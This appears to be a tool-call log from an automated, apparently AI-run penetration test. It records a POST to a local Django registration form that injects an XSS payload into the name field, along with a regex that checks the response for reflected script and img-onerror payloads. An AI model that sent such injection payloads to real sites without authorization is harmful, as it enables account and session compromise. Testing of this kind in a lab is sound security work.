# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Call ID**: 3ELKdyXHNhWdV6IZJeZMdoptHFf

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg'
https: auto
keyword: <script>
method: POST
post-params: csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg&name=<script>alert(document.domain)</script>&password=testpass1234
redirect-times: 0
regexp-match: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32790/accounts/register/step1/)
[info] request packet (450 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg
Content-Type: application/x-www-form-urlencoded
Content-Length: 133

csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg&name=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&password=testpass1234
[info] remote 127.0.0.1:32790 is open
[info] dns: 157ns, connect: 151.502µs, server: 13.946189ms, total: 14.41192ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:450] saved to /home/djx/yakit-projects/temp/http-request-163956369.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-291310240.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 28 May 2026 07:15:00 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=pfeh49d4jur93jerth1ogm87hpla5iwy; expires=Thu, 11 Jun 2026 07:15:00 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


[info] searching keyword pattern: <script>
[info] searching regexp pattern: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
``````````

## STDERR

(empty)
